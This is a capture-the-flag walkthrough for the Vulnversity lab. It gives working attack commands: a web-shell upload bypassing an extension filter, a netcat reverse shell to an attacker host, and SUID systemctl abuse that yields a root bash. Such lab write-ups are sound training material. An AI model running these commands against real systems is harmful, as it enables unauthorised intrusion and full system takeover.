# Vulnversity — Walkthrough

**Difficulty:** Easy | **Category:** Web Upload / Linux Privesc

## Recon
```bash
nmap -sV -p- -T4 <TARGET_IP>
```
Notable ports: 21, 22, 139/445, 3333 (custom upload service), 3128 (Squid proxy).

## Content Discovery
```bash
gobuster dir -u http://<TARGET_IP>:3333 -w /usr/share/wordlists/dirb/common.txt
```
Locates `/internal/` hosting a file upload form.

## Exploitation
`.php` blocked by extension filter — bypass:
```bash
cp shell.php shell.phtml
```
Upload, then trigger:
```bash
curl "http://<TARGET_IP>:3333/internal/uploads/shell.phtml?cmd=id"
```
Reverse shell:
```bash
curl "http://<TARGET_IP>:3333/internal/uploads/shell.phtml?cmd=nc+-e+/bin/bash+<ATTACKER_IP>+4444"
nc -lvnp 4444
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
Locate user flag:
```bash
find / -iname "user.txt" 2>/dev/null
```

## Privilege Escalation
```bash
find / -perm -4000 2>/dev/null
```
`systemctl` (or similar) is SUID:
```bash
TF=$(mktemp).service
cat <<EOF > $TF
[Service]
Type=oneshot
ExecStart=/bin/sh -c "chmod +s /bin/bash"
[Install]
WantedBy=multi-user.target
EOF
systemctl link $TF
systemctl enable --now $TF
/bin/bash -p
```
```bash
cat /root/root.txt
```
